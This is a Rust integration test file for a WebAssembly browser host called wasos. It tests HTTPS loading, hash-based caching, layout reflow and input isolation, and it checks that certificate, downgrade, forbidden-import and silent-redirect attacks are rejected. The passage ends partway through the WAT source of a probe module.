#[test]
fn browser_loader_feature_boundary() {
    #[cfg(not(all(feature = "https", feature = "nav", feature = "cache", feature = "abi")))]
    {
        use wasos_protocol::{LoadError, sha256};
        let host = wasos_app::boot().unwrap();
        let s = host.open_session().unwrap();
        let addr = "127.0.0.1:443".parse().unwrap();
        assert_eq!(
            host.navigate_and_load_wasm(
                s.id(),
                addr,
                "https://apps.wasos.local/canvas.wasm",
                160,
                100,
                None,
                None,
            ),
            Err(LoadError::Unavailable)
        );
        assert_ne!(sha256(b"a"), sha256(b"b"));
    }
}

#[cfg(all(
    feature = "https",
    feature = "nav",
    feature = "cache",
    feature = "abi",
    feature = "shell",
    feature = "surface",
    feature = "input"
))]
mod browser_suite {
    use std::collections::BTreeMap;
    use std::path::Path;
    use wasos_https::local_server::LocalDirTlsServer;
    use wasos_https::test_support::{TestHttpResponse, TestPki, TestTlsServer};
    use wasos_protocol::{
        AbiError, AbiEvent, AbiEventKind, AbiNavRequest, ColorRgba, HttpsError, InputError,
        InputEvent, LoadError, LoadSource, NavDecision, NavMode, PointerAction, Rect,
        VerifiedOrigin,
    };

    fn fixture(name: &str) -> Vec<u8> {
        let path = Path::new(env!("CARGO_MANIFEST_DIR"))
            .join("tests/fixtures")
            .join(format!("{name}.wasm"));
        std::fs::read(path).unwrap()
    }

    pub fn run_navigate_cache() {
        let pki = TestPki::generate("apps.wasos.local");
        let canvas_bytes = include_bytes!("../../../www/canvas.wasm").to_vec();
        let paddle_bytes = include_bytes!("../../../www/paddle.wasm").to_vec();

        let mut routes = BTreeMap::new();
        routes.insert(
            "/canvas.wasm".to_owned(),
            TestHttpResponse::Ok {
                content_type: "application/wasm".to_owned(),
                body: canvas_bytes,
            },
        );
        routes.insert(
            "/paddle.wasm".to_owned(),
            TestHttpResponse::Ok {
                content_type: "application/wasm".to_owned(),
                body: paddle_bytes,
            },
        );
        let server = TestTlsServer::start_router(&pki, routes);
        let port = server.addr().port();

        let host = wasos_app::boot().unwrap();
        host.add_https_trusted_ca(pki.ca_der.clone()).unwrap();
        let tab = host
            .open_tab(VerifiedOrigin::https("apps.wasos.local", Some(port)).unwrap())
            .unwrap();
        let sid = host.tab_session(tab).unwrap();
        let surf = host
            .create_tab_surface(tab, Rect::new(0, 48, 160, 100).unwrap())
            .unwrap();

        let canvas_url = format!("https://apps.wasos.local:{port}/canvas.wasm");
        let paddle_url = format!("https://apps.wasos.local:{port}/paddle.wasm");

        let first = host
            .navigate_and_load_wasm(sid, server.addr(), &canvas_url, 160, 100, None, None)
            .unwrap();
        assert_eq!(first.source, LoadSource::Downloaded);
        assert_eq!(server.request_count(), 1);
        host.step_interactive_session(sid, first.instance, surf, 16, 100)
            .unwrap();
        assert_eq!(
            host.surface_pixel(sid, surf, 77, 47),
            Ok(Some(ColorRgba::new(0, 235, 140, 255)))
        );

        let second = host
            .navigate_and_load_wasm(
                sid,
                server.addr(),
                &paddle_url,
                160,
                100,
                None,
                Some(first.instance),
            )
            .unwrap();
        assert_eq!(second.source, LoadSource::Downloaded);
        assert_eq!(server.request_count(), 2);
        assert_eq!(
            host.destroy_abi_app(sid, first.instance),
            Err(AbiError::InstanceNotFound)
        );
        host.step_interactive_session(sid, second.instance, surf, 16, 116)
            .unwrap();
        assert_eq!(
            host.surface_pixel(sid, surf, 70, 91),
            Ok(Some(ColorRgba::new(70, 225, 255, 255)))
        );

        let back_entry = host.nav_back(sid).unwrap().unwrap();
        assert_eq!(back_entry.route.path(), "/canvas.wasm");
        let cached = host
            .load_wasm_without_nav(
                sid,
                server.addr(),
                &canvas_url,
                160,
                100,
                Some(first.hash),
                Some(second.instance),
            )
            .unwrap();
        assert_eq!(cached.source, LoadSource::CacheHit);
        assert_eq!(cached.hash, first.hash);
        assert_eq!(server.request_count(), 2);
        host.step_interactive_session(sid, cached.instance, surf, 16, 132)
            .unwrap();
        assert_eq!(
            host.surface_pixel(sid, surf, 77, 47),
            Ok(Some(ColorRgba::new(0, 235, 140, 255)))
        );

        let fwd_entry = host.nav_forward(sid).unwrap().unwrap();
        assert_eq!(fwd_entry.route.path(), "/paddle.wasm");
        let cached_fwd = host
            .load_wasm_without_nav(
                sid,
                server.addr(),
                &paddle_url,
                160,
                100,
                Some(second.hash),
                Some(cached.instance),
            )
            .unwrap();
        assert_eq!(cached_fwd.source, LoadSource::CacheHit);
        assert_eq!(cached_fwd.hash, second.hash);
        assert_eq!(server.request_count(), 2);
        host.step_interactive_session(sid, cached_fwd.instance, surf, 16, 148)
            .unwrap();
        assert_eq!(
            host.surface_pixel(sid, surf, 70, 91),
            Ok(Some(ColorRgba::new(70, 225, 255, 255)))
        );
    }

    pub fn run_attack() {
        let pki = TestPki::generate("apps.wasos.local");
        let untrusted_pki = TestPki::generate("apps.wasos.local");
        let canvas_bytes = include_bytes!("../../../www/canvas.wasm").to_vec();
        let evil_bytes = fixture("import");

        let mut routes = BTreeMap::new();
        routes.insert(
            "/canvas.wasm".to_owned(),
            TestHttpResponse::Ok {
                content_type: "application/wasm".to_owned(),
                body: canvas_bytes,
            },
        );
        routes.insert(
            "/evil.wasm".to_owned(),
            TestHttpResponse::Ok {
                content_type: "application/wasm".to_owned(),
                body: evil_bytes,
            },
        );
        let server = TestTlsServer::start_router(&pki, routes);
        let rogue_server = TestTlsServer::start(
            &untrusted_pki,
            vec![TestHttpResponse::Ok {
                content_type: "application/wasm".to_owned(),
                body: include_bytes!("../../../www/paddle.wasm").to_vec(),
            }],
        );
        let port = server.addr().port();
        let rogue_port = rogue_server.addr().port();

        let host = wasos_app::boot().unwrap();
        host.add_https_trusted_ca(pki.ca_der.clone()).unwrap();
        let tab = host
            .open_tab(VerifiedOrigin::https("apps.wasos.local", Some(port)).unwrap())
            .unwrap();
        let sid = host.tab_session(tab).unwrap();
        let surf = host
            .create_tab_surface(tab, Rect::new(0, 48, 160, 100).unwrap())
            .unwrap();

        let canvas_url = format!("https://apps.wasos.local:{port}/canvas.wasm");
        let healthy = host
            .navigate_and_load_wasm(sid, server.addr(), &canvas_url, 160, 100, None, None)
            .unwrap();

        assert_eq!(
            host.navigate_and_load_wasm(
                sid,
                server.addr(),
                "http://apps.wasos.local/canvas.wasm",
                160,
                100,
                None,
                Some(healthy.instance),
            ),
            Err(LoadError::InvalidUrl)
        );
        assert_eq!(
            host.navigate_and_load_wasm(
                sid,
                rogue_server.addr(),
                &format!("https://apps.wasos.local:{rogue_port}/paddle.wasm"),
                160,
                100,
                None,
                Some(healthy.instance),
            ),
            Err(LoadError::Https(HttpsError::InvalidCertificate))
        );
        assert_eq!(
            host.navigate_and_load_wasm(
                sid,
                server.addr(),
                &format!("https://apps.wasos.local:{port}/missing.wasm"),
                160,
                100,
                None,
                Some(healthy.instance),
            ),
            Err(LoadError::Https(HttpsError::HttpStatus(404)))
        );
        assert_eq!(
            host.navigate_and_load_wasm(
                sid,
                server.addr(),
                &format!("https://apps.wasos.local:{port}/evil.wasm"),
                160,
                100,
                None,
                Some(healthy.instance),
            ),
            Err(LoadError::Abi(AbiError::ForbiddenImport))
        );

        host.step_interactive_session(sid, healthy.instance, surf, 16, 200)
            .unwrap();
        assert_eq!(
            host.surface_pixel(sid, surf, 77, 47),
            Ok(Some(ColorRgba::new(0, 235, 140, 255)))
        );
    }

    pub fn run_blog_responsive_reflow() {
        let dir = std::env::temp_dir().join(format!("wasos-blog-test-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(
            dir.join("blog.wasm"),
            include_bytes!("../../../www/blog.wasm").to_vec(),
        )
        .unwrap();

        let server = LocalDirTlsServer::start(dir.clone(), "wasos.local", &[], 0, false).unwrap();
        let port = server.addr().port();

        let host = wasos_app::boot().unwrap();
        host.add_https_trusted_ca(server.ca_der().to_vec()).unwrap();
        let tab = host
            .open_tab(VerifiedOrigin::https("wasos.local", Some(port)).unwrap())
            .unwrap();
        let sid = host.tab_session(tab).unwrap();
        let surf = host
            .create_tab_surface(tab, Rect::new(0, 56, 800, 520).unwrap())
            .unwrap();

        let url = format!("https://wasos.local:{port}/blog.wasm");
        let app = host
            .navigate_and_load_wasm(sid, server.addr(), &url, 800, 520, None, None)
            .unwrap();
        host.step_interactive_session(sid, app.instance, surf, 16, 100)
            .unwrap();

        assert_eq!(host.surface_dimensions(sid, surf), Ok((800, 520)));
        // Escritorio >= 620px: barra lateral oscura en x=4, fondo de papel en x=216.
        assert_eq!(
            host.surface_pixel(sid, surf, 4, 120),
            Ok(Some(ColorRgba::new(22, 27, 38, 255)))
        );
        assert_eq!(
            host.surface_pixel(sid, surf, 216, 120),
            Ok(Some(ColorRgba::new(247, 248, 250, 255)))
        );

        let resize = [AbiEvent {
            kind: AbiEventKind::Resize,
            a: 440,
            b: 520,
            c: 1000,
        }];
        let rep = host
            .step_interactive_session_with_events(sid, app.instance, surf, 16, 116, &resize)
            .unwrap();
        assert!(rep.presented.is_some());
        assert_eq!(host.surface_dimensions(sid, surf), Ok((440, 520)));

        // Móvil < 620px: cabecera arriba (y=16 oscuro) y lectura a ancho completo (y=120 papel).
        assert_eq!(
            host.surface_pixel(sid, surf, 4, 16),
            Ok(Some(ColorRgba::new(22, 27, 38, 255)))
        );
        assert_eq!(
            host.surface_pixel(sid, surf, 4, 120),
            Ok(Some(ColorRgba::new(247, 248, 250, 255)))
        );

        let _ = std::fs::remove_dir_all(&dir);
    }

    pub fn run_blog_scroll_and_isolation() {
        let host = wasos_app::boot().unwrap();
        let blog_bytes = include_bytes!("../../../www/blog.wasm").to_vec();

        let tab = host
            .open_tab(VerifiedOrigin::https("wasos.local", None).unwrap())
            .unwrap();
        let sid = host.tab_session(tab).unwrap();
        let surf = host
            .create_tab_surface(tab, Rect::new(0, 56, 760, 420).unwrap())
            .unwrap();
        let inst = host.spawn_abi_app(sid, &blog_bytes, 760, 420).unwrap();

        host.activate_tab(tab).unwrap();
        host.step_interactive_session(sid, inst, surf, 16, 100)
            .unwrap();
        let before_scroll = host.surface_framebuffer(sid, surf).unwrap().unwrap();

        host.dispatch_input(InputEvent::wheel(-3).unwrap()).unwrap();
        let rep = host
            .step_interactive_session(sid, inst, surf, 16, 116)
            .unwrap();
        assert_eq!(rep.events_consumed, 1);
        let after_scroll = host.surface_framebuffer(sid, surf).unwrap().unwrap();
        assert_ne!(before_scroll, after_scroll);

        // Clic en el segundo artículo dentro de la barra lateral (y=118..160).
        host.dispatch_input(InputEvent::pointer(60, 130, PointerAction::Down))
            .unwrap();
        host.step_interactive_session(sid, inst, surf, 16, 132)
            .unwrap();
        let after_article = host.surface_framebuffer(sid, surf).unwrap().unwrap();
        assert_ne!(after_scroll, after_article);

        // Diálogo del host retiene rueda y entrada sin filtrarse al blog.
        host.enter_host_dialog().unwrap();
        assert_eq!(
            host.dispatch_input(InputEvent::wheel(-2).unwrap()),
            Err(InputError::HostDialogActive)
        );
        let rep_blocked = host
            .step_interactive_session(sid, inst, surf, 16, 148)
            .unwrap();
        assert_eq!(rep_blocked.events_consumed, 0);
        assert!(rep_blocked.presented.is_none());
    }

    pub fn run_hyperlink_same_and_cross_origin() {
        let dir = std::env::temp_dir().join(format!("wasos-links-test-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(
            dir.join("index.wasm"),
            include_bytes!("../../../www/index.wasm").to_vec(),
        )
        .unwrap();
        std::fs::write(
            dir.join("blog.wasm"),
            include_bytes!("../../../www/blog.wasm").to_vec(),
        )
        .unwrap();
        std::fs::write(
            dir.join("paddle.wasm"),
            include_bytes!("../../../www/paddle.wasm").to_vec(),
        )
        .unwrap();

        let server =
            LocalDirTlsServer::start(dir.clone(), "wasos.local", &["apps.wasos.local"], 0, false)
                .unwrap();
        let port = server.addr().port();

        let host = wasos_app::boot().unwrap();
        host.add_https_trusted_ca(server.ca_der().to_vec()).unwrap();
        let origin = VerifiedOrigin::https("wasos.local", Some(port)).unwrap();
        let tab = host.open_tab(origin.clone()).unwrap();
        let sid = host.tab_session(tab).unwrap();
        let surf = host
            .create_tab_surface(tab, Rect::new(0, 56, 800, 540).unwrap())
            .unwrap();

        let index_url = format!("https://wasos.local:{port}/index.wasm");
        let index_app = host
            .navigate_and_load_wasm(sid, server.addr(), &index_url, 800, 540, None, None)
            .unwrap();
        let rep_init = host
            .step_interactive_session(sid, index_app.instance, surf, 16, 100)
            .unwrap();
        assert_eq!(rep_init.nav_request, None);

        // Clic en tarjeta 0 ("Blog WasOS" -> "/blog.wasm", mismo origen).
        host.dispatch_input(InputEvent::pointer(100, 120, PointerAction::Down))
            .unwrap();
        let rep_click_blog = host
            .step_interactive_session(sid, index_app.instance, surf, 16, 116)
            .unwrap();
        assert_eq!(
            rep_click_blog.nav_request,
            Some(AbiNavRequest::parse("/blog.wasm", NavMode::Push).unwrap())
        );
        let decision_same = host
            .evaluate_nav_request(
                &index_app.origin,
                rep_click_blog.nav_request.as_ref().unwrap(),
            )
            .unwrap();
        let target_blog = match decision_same {
            NavDecision::LoadSameOrigin { target_url, .. } => target_url,
            other => panic!("esperaba LoadSameOrigin, recibí {other:?}"),
        };
        let blog_app = host
            .navigate_and_load_wasm(
                sid,
                server.addr(),
                &target_blog,
                800,
                540,
                None,
                Some(index_app.instance),
            )
            .unwrap();
        host.step_interactive_session(sid, blog_app.instance, surf, 16, 132)
            .unwrap();

        // Volver atrás con cache SHA-256 sin nueva descarga TLS.
        let reqs_before = server.request_count();
        let back = host.nav_back(sid).unwrap().unwrap();
        assert_eq!(back.route.path(), "/index.wasm");
        let index_cached = host
            .load_wasm_without_nav(
                sid,
                server.addr(),
                &index_url,
                800,
                540,
                Some(index_app.hash),
                Some(blog_app.instance),
            )
            .unwrap();
        assert_eq!(index_cached.source, LoadSource::CacheHit);
        assert_eq!(server.request_count(), reqs_before);

        // Dibujar tarjetas en index antes de clicar tarjeta 4 (fila 2, col 0 -> y ~ 340).
        host.step_interactive_session(sid, index_cached.instance, surf, 16, 148)
            .unwrap();
        host.dispatch_input(InputEvent::pointer(100, 340, PointerAction::Down))
            .unwrap();
        let rep_cross = host
            .step_interactive_session(sid, index_cached.instance, surf, 16, 164)
            .unwrap();
        let req_cross = rep_cross.nav_request.unwrap();
        assert_eq!(
            host.evaluate_nav_request(&index_cached.origin, &req_cross),
            Ok(NavDecision::RequireHostConfirmation {
                target_url: "http://127.0.0.1:8080/paddle.wasm".to_owned(),
                target_origin: VerifiedOrigin::http_loopback("127.0.0.1", Some(8080)).unwrap(),
            })
        );

        let _ = std::fs::remove_dir_all(&dir);
    }

    pub fn run_hyperlink_silent_redirect_attack() {
        let host = wasos_app::boot().unwrap();
        let attack_bytes = fixture("abi_nav_attack");

        let tab = host
            .open_tab(VerifiedOrigin::https("wasos.local", None).unwrap())
            .unwrap();
        let sid = host.tab_session(tab).unwrap();
        let surf = host
            .create_tab_surface(tab, Rect::new(0, 56, 64, 64).unwrap())
            .unwrap();
        let inst = host.spawn_abi_app(sid, &attack_bytes, 64, 64).unwrap();

        host.activate_tab(tab).unwrap();
        // Frame sin clic: intento de redirección automática bloqueado.
        let rep_silent = host
            .step_interactive_session(sid, inst, surf, 16, 100)
            .unwrap();
        assert_eq!(rep_silent.nav_request, None);

        // Clic válido, pero URL http:// prohibida: también rechazado.
        host.dispatch_input(InputEvent::pointer(10, 10, PointerAction::Down))
            .unwrap();
        let rep_http = host
            .step_interactive_session(sid, inst, surf, 16, 116)
            .unwrap();
        assert_eq!(rep_http.nav_request, None);
    }
}

#[cfg(all(
    feature = "https",
    feature = "nav",
    feature = "cache",
    feature = "abi",
    feature = "shell",
    feature = "surface",
    feature = "input"
))]
#[test]
fn https_wasm_navigate_cache() {
    browser_suite::run_navigate_cache();
}

#[cfg(all(
    feature = "https",
    feature = "nav",
    feature = "cache",
    feature = "abi",
    feature = "shell",
    feature = "surface",
    feature = "input"
))]
#[test]
fn https_wasm_attack() {
    browser_suite::run_attack();
}

#[cfg(all(
    feature = "https",
    feature = "nav",
    feature = "cache",
    feature = "abi",
    feature = "shell",
    feature = "surface",
    feature = "input"
))]
#[test]
fn blog_responsive_reflow() {
    browser_suite::run_blog_responsive_reflow();
}

#[cfg(all(
    feature = "https",
    feature = "nav",
    feature = "cache",
    feature = "abi",
    feature = "shell",
    feature = "surface",
    feature = "input"
))]
#[test]
fn blog_scroll_and_isolation() {
    browser_suite::run_blog_scroll_and_isolation();
}

#[cfg(all(
    feature = "https",
    feature = "nav",
    feature = "cache",
    feature = "abi",
    feature = "shell",
    feature = "surface",
    feature = "input"
))]
#[test]
fn hyperlink_same_and_cross_origin() {
    browser_suite::run_hyperlink_same_and_cross_origin();
}

#[cfg(all(
    feature = "https",
    feature = "nav",
    feature = "cache",
    feature = "abi",
    feature = "shell",
    feature = "surface",
    feature = "input"
))]
#[test]
fn hyperlink_silent_redirect_attack() {
    browser_suite::run_hyperlink_silent_redirect_attack();
}

#[cfg(all(
    feature = "https",
    feature = "nav",
    feature = "cache",
    feature = "abi",
    feature = "shell",
    feature = "surface",
    feature = "input",
    feature = "blocks",
    feature = "net"
))]
mod or01_suite {
    use std::collections::BTreeMap;
    use std::net::{IpAddr, Ipv4Addr, SocketAddr};
    use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
    use std::sync::{Arc, Mutex};
    use std::thread;
    use std::time::Duration;
    use wasos_blocks::publish_bao;
    use wasos_https::test_support::{TestHttpResponse, TestPki, TestTlsServer};
    use wasos_protocol::{
        AbiError, Blake3Hash, BlockError, ByteRange, FetchDnsResolver, FetchError, FetchLimits,
        FetchRequest, FetchTransport, LoadError, NavError, NetUrl, RangeResponse, RangeTransport,
        Rect, VerifiedOrigin,
    };

    struct MockDns {
        entries: BTreeMap<String, Vec<IpAddr>>,
    }

    impl FetchDnsResolver for MockDns {
        fn resolve(&self, host: &str) -> Result<Vec<IpAddr>, FetchError> {
            self.entries
                .get(&host.to_ascii_lowercase())
                .cloned()
                .ok_or(FetchError::TransportFailed)
        }
    }

    struct CountingFetchTransport {
        responses: BTreeMap<String, Vec<u8>>,
        calls: Arc<Mutex<Vec<String>>>,
        bytes: Arc<AtomicUsize>,
    }

    impl FetchTransport for CountingFetchTransport {
        fn send_fetch(
            &self,
            _resolved: SocketAddr,
            req: &FetchRequest,
            _limits: FetchLimits,
            cancelled: &AtomicBool,
        ) -> Result<(u16, Option<String>, Vec<u8>), FetchError> {
            if cancelled.load(Ordering::Acquire) {
                return Err(FetchError::Cancelled);
            }
            let key = format!("{}{}", req.url.host(), req.url.path_and_query());
            self.calls.lock().unwrap().push(key.clone());
            match self.responses.get(&key) {
                Some(body) => {
                    self.bytes.fetch_add(body.len(), Ordering::AcqRel);
                    Ok((
                        200,
                        Some("application/octet-stream".to_owned()),
                        body.clone(),
                    ))
                }
                None => Ok((404, Some("text/plain".to_owned()), b"missing".to_vec())),
            }
        }
    }

    struct CountingRangeTransport {
        data: Vec<u8>,
        calls: Arc<AtomicUsize>,
        bytes: Arc<AtomicUsize>,
    }

    impl RangeTransport for CountingRangeTransport {
        fn fetch_range(
            &self,
            _url: &NetUrl,
            range: ByteRange,
        ) -> Result<RangeResponse, BlockError> {
            self.calls.fetch_add(1, Ordering::AcqRel);
            let start = range.start as usize;
            let end = range.end as usize;
            if start >= self.data.len() || end >= self.data.len() || start > end {
                return Err(BlockError::InvalidRange);
            }
            let slice = self.data[start..=end].to_vec();
            self.bytes.fetch_add(slice.len(), Ordering::AcqRel);
            Ok(RangeResponse {
                status: 206,
                content_range: format!("bytes {start}-{end}/{}", self.data.len()),
                body: slice,
            })
        }
    }

    fn wat_escape(s: &str) -> String {
        s.replace('\\', "\\\\").replace('"', "\\\"")
    }

    /// Módulo Wasm configurable para OR01:
    /// - En `wasos_init`: intenta `resource_info(0)`, `resource_read_start(res_a_id, 0, 16)`,
    ///   `fetch_start("GET", init_url_1)`, `fetch_start("GET", init_url_2)` y guarda los resultados.
    /// - En `wasos_frame`:
    ///   - Emite `INIT:r=<i32>,rr=<i64>,f1=<i64>,f2=<i64>` via `log`
    ///   - Intenta leer `resource_info(0)` + `resource_read_start`/`resource_read_poll` y loguea `FRAME_RES:...`
    ///   - Intenta `fetch_start("GET", frame_url)` + `fetch_poll` y loguea `FRAME_FETCH:...`
    fn or01_probe_wasm(
        res_a_id: u64,
        init_url_1: &str,
        init_url_2: &str,
        frame_url: &str,
        trap_in_init: bool,
    ) -> Vec<u8> {
        let u1 = wat_escape(init_url_1);
        let u2 = wat_escape(init_url_2);
        let uf = wat_escape(frame_url);
        let u1_len = init_url_1.len();
        let u2_len = init_url_2.len();
        let uf_len = frame_url.len();
        let trap_stmt = if trap_in_init { "(unreachable)" } else { "" };

        let src = format!(
            r#"(module
                (import "wasos_v1" "log" (func $log (param i32 i32) (result i32)))
                (import "wasos_v1" "io_submit" (func $io_submit (param i32 i32) (result i32)))
                (import "wasos_v1" "io_poll" (func $io_poll (param i32 i32) (result i32)))
                (memory (export "memory") 1)
                (data (i32.const 0) "{u1}")
                (data (i32.const 256) "{u2}")
                (data (i32.const 512) "{uf}")
                (global $next_id (mut i64) (i64.const 1))
                (global $init_ri (mut i32) (i32.const 0))
                (global $init_rr (mut i64) (i64.const 0))
                (global $init_f1 (mut i64) (i64.const 0))
                (global $init_f2 (mut i64) (i64.const 0))
                (global $frame_done (mut i32) (i32.const 0))
                (global $fr_req (mut i64) (i64.const 0))
                (global $ff_req (mut i64) (i64.const 0))
                (global $fr_done (mut i32) (i32.const 0))
                (global $ff_done (mut i32) (i32.const 0))
                (global $fr_val (mut i32) (i32.const 0))
                (global $ff_val (mut i32) (i32.const 0))
                (global $fr_ready (mut i32) (i32.const 0))
                (global $ff_ready (mut i32) (i32.const 0))

                (func $next_req_id (result i64)
                    (local $id i64)
                    (local.set $id (global.get $next_id))
                    (global.set $next_id (i64.add (local.get $id) (i64.const 1)))
                    (local.get $id)
                )
                (func $resource_info (param $idx i32) (param $out i32) (result i32)
                    (local $rc i32)
                    (memory.fill (i32.const 16384) (i32.const 0) (i32.const 96))
                    (i64.store (i32.const 16384) (call $next_req_id))
                    (i32.store16 (i32.const 16392) (i32.const 10))
                    (i64.store (i32.const 16416) (i64.extend_i32_u (local.get $idx)))
                    (i32.store (i32.const 16440) (local.get $out))
                    (i32.store (i32.const 16444) (i32.const 16))
                    (local.set $rc (call $io_submit (i32.const 16384) (i32.const 1)))
                    (if (i32.lt_s (local.get $rc) (i32.const 0)) (then (return (local.get $rc))))
                    (local.set $rc (call $io_poll (i32.const 16448) (i32.const 1)))
                    (if (i32.le_s (local.get $rc) (i32.const 0)) (then (return (i32.const -5))))
                    (local.set $rc (i32.load (i32.const 16456)))
                    (if (local.get $rc) (then (return (local.get $rc))))
                    (i32.wrap_i64 (i64.load (i32.const 16464)))
                )
                (func $record_cq (param $cq i32)
                    (local $id i64)
                    (local $st i32)
                    (local $val i32)
                    (local.set $id (i64.load (local.get $cq)))
                    (local.set $st (i32.load (i32.add (local.get $cq) (i32.const 8))))
                    (local.set $val (select (local.get $st) (i32.wrap_i64 (i64.load (i32.add (local.get $cq) (i32.const 16)))) (i32.lt_s (local.get $st) (i32.const 0))))
                    (if (i64.eq (local.get $id) (global.get $fr_req))
                        (then
                            (global.set $fr_val (local.get $val))
                            (global.set $fr_ready (i32.const 1))
                        )
                    )
                    (if (i64.eq (local.get $id) (global.get $ff_req))
                        (then
                            (global.set $ff_val (local.get $val))
                            (global.set $ff_ready (i32.const 1))
                        )
                    )
                )
                (func $drain_one (param $cq i32) (result i32)
                    (local $got i32)
                    (local.set $got (call $io_poll (local.get $cq) (i32.const 1)))
                    (if (i32.le_s (local.get $got) (i32.const 0)) (then (return (i32.const 0))))
                    (call $record_cq (local.get $cq))
                    (i32.const 1)
                )
                (func $resource_read_start (param $res i64) (param $off i64) (param $len i32) (result i64)
                    (local $id i64)
                    (local $rc i32)
                    (local $cid i64)
                    (local $st i32)
                    (local.set $id (call $next_req_id))
                    (memory.fill (i32.const 16384) (i32.const 0) (i32.const 96))
                    (i64.store (i32.const 16384) (local.get $id))
                    (i32.store16 (i32.const 16392) (i32.const 11))
                    (i64.store (i32.const 16400) (local.get $res))
                    (i64.store (i32.const 16408) (local.get $off))
                    (i64.store (i32.const 16416) (i64.extend_i32_u (local.get $len)))
                    (i32.store (i32.const 16440) (i32.const 4096))
                    (i32.store (i32.const 16444) (i32.const 256))
                    (local.set $rc (call $io_submit (i32.const 16384) (i32.const 1)))
                    (if (i32.lt_s (local.get $rc) (i32.const 0)) (then (return (i64.extend_i32_s (local.get $rc)))))
                    (local.set $rc (call $io_poll (i32.const 16448) (i32.const 1)))
                    (if (i32.gt_s (local.get $rc) (i32.const 0))
                        (then
                            (local.set $cid (i64.load (i32.const 16448)))
                            (local.set $st (i32.load (i32.const 16456)))
                            (if (i32.and (i64.eq (local.get $cid) (local.get $id)) (i32.lt_s (local.get $st) (i32.const 0)))
                                (then (return (i64.extend_i32_s (local.get $st))))
                            )
                            (call $record_cq (i32.const 16448))
                        )
                    )
                    (local.get $id)
                )
                (func $resource_read_poll (param $req i64) (param $out i32) (param $cap i32) (result i32)
                    (drop (call $drain_one (i32.const 16448)))
                    (if (global.get $fr_ready) (then (return (global.get $fr_val))))
                    (i32.const 0)
                )
                (func $fetch_start (param $method i32) (param $ptr i32) (param $len i32) (param $bptr i32) (param $blen i32) (result i64)
                    (local $id i64)
                    (local $rc i32)
                    (local $cid i64)
                    (local $st i32)
                    (local.set $id (call $next_req_id))
                    (memory.fill (i32.const 16384) (i32.const 0) (i32.const 96))
                    (i64.store (i32.const 16384) (local.get $id))
                    (i32.store16 (i32.const 16392) (i32.const 20))
                    (i64.store (i32.const 16416) (i64.extend_i32_u (local.get $method)))
                    (i32.store (i32.const 16432) (local.get $ptr))
                    (i32.store (i32.const 16436) (local.get $len))
                    (i32.store (i32.const 16440) (i32.const 8192))
                    (i32.store (i32.const 16444) (i32.const 256))
                    (local.set $rc (call $io_submit (i32.const 16384) (i32.const 1)))
                    (if (i32.lt_s (local.get $rc) (i32.const 0)) (then (return (i64.extend_i32_s (local.get $rc)))))
                    (local.set $rc (call $io_poll (i32.const 16448) (i32.const 1)))
                    (if (i32.gt_s (local.get $rc) (i32.const 0))
                        (then
                            (local.set $cid (i64.load (i32.const 16448)))
                            (local.set $st (i32.load (i32.const 16456)))
                            (if (i32.and (i64.eq (local.get $cid) (local.get $id)) (i32.lt_s (local.get $st) (i32.const 0)))
                                (then (return (i64.extend_i32_s (local.get $st))))
                            )
                            (call $record_cq (i32.const 16448))
                        )
                    )
                    (local.get $id)
                )
                (func $fetch_poll (param $req i64) (param $out i32) (param $cap i32) (result i32)
                    (drop (call $drain_one (i32.const 16448)))
                    (if (global.get $ff_ready) (then (return (global.get $ff_val))))
                    (i32.const 0)
                )

                (func $write_byte (param $off i32) (param $b i32) (result i32)
                    (i32.store8 (local.get $off) (local.get $b))
                    (i32.add (local.get $off) (i32.const 1))
                )
                (func $write_i64_dec (param $off i32) (param $val i64) (result i32)
                    (local $cur i64)
                    (local $len i32)
                    (local $start i32)
                    (local $i i32)
                    (local $j i32)
                    (local $tmp i32)
                    (if (i64.lt_s (local.get $val) (i64.const 0))
                        (then
                            (local.set $off (call $write_byte (local.get $off) (i32.const 45)))
                            (local.set $cur (i64.sub (i64.const 0) (local.get $val)))
                        )
                        (else
                            (local.set $cur (local.get $val))
                        )
                    )
                    (local.set $start (local.get $off))
                    (if (i64.eqz (local.get $cur))
                        (then
                            (return (call $write_byte (local.get $off) (i32.const 48)))
                        )
                    )
                    (block $done
                        (loop $lp
                            (br_if $done (i64.eqz (local.get $cur)))
                            (local.set $off
                                (call $write_byte
                                    (local.get $off)
                                    (i32.add (i32.const 48) (i32.wrap_i64 (i64.rem_u (local.get $cur) (i64.const 10))))
                                )
                            )
                            (local.set $cur (i64.div_u (local.get $cur) (i64.const 10)))
                            (br $lp)
                        )
                    )
                    (local.set $i (local.get $start))
                    (local.set $j (i32.sub (local.get $off) (i32.const 1)))
                    (block $rev_done
                        (loop $rev
                            (br_if $rev_done (i32.ge_u (local.get $i) (local.get $j)))
                            (local.set $tmp (i32.load8_u (local.get $i)))
                            (i32.store8 (local.get $i) (i32.load8_u (local.get $j)))
                            (i32.store8 (local.get $j) (local.get $tmp))
                            (local.set $i (i32.add (local.get $i) (i32.const 1)))
                            (local.set $j (i32.sub (local.get $j) (i32.const 1)))
                            (br $rev)
                        )
                    )
                    (local.get $off)
                )

                (func $log_tag_val (param $c0 i32) (param $c1 i32) (param $val i64)
                    (local $p i32)
                    (local.set $p (i32.const 2048))
                    (local.set $p (call $write_byte (local.get $p) (local.get $c0)))
                    (local.set $p (call $write_byte (local.get $p) (local.get $c1)))
                    (local.set $p (call $write_byte (local.get $p) (i32.const 61))) ;; '='
                    (local.set $p (call $write_i64_dec (local.get $p) (local.get $val)))
                    (drop (call $log (i32.const 2048) (i32.sub (local.get $p) (i32.const 2048))))
                )

                (func (export "wasos_init") (param i32 i32)
                    (global.set $init_ri (call $resource_info (i32.const 0) (i32.const 1024)))
                    (global.set $init_rr (call $resource_read_start (i64.const {res_a_id}) (i64.const 0) (i32.const 16)))
                    (global.set $init_f1 (call $fetch_start (i32.const 1) (i32.const 0) (i32.const {u1_len}) (i32.const 0) (i32.const 0)))
                    (global.set $init_f2 (call $fetch_start (i32.const 1) (i32.const 256) (i32.const {u2_len}) (i32.const 0) (i32.const 0)))
                    {trap_stmt}
                )

                (func (export "wasos_frame") (param i32)
                    (local $ri i32)
                    (local $rid i64)
                    (local $pr i32)
                    (local $pf i32)
                    (if (i32.eqz (global.get $frame_done))
                        (then
                            (global.set $frame_done (i32.const 1))
